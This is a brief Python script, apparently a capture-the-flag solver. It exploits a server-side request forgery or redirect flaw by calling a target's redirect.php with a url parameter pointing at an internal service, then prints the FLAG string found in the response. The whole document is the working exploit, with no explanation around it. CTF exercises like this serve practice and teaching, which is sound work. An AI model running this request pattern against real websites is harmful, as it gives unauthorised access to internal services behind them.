import sys, re, urllib.request, urllib.parse
base = sys.argv[1].rstrip('/')
body = urllib.request.urlopen(base + '/redirect.php?url=' + urllib.parse.quote('http://internal-service/')).read().decode()
m = re.search(r'FLAG\{[^}]+\}', body)
if not m: sys.exit('no flag: ' + body[:500])
print(m.group(0))
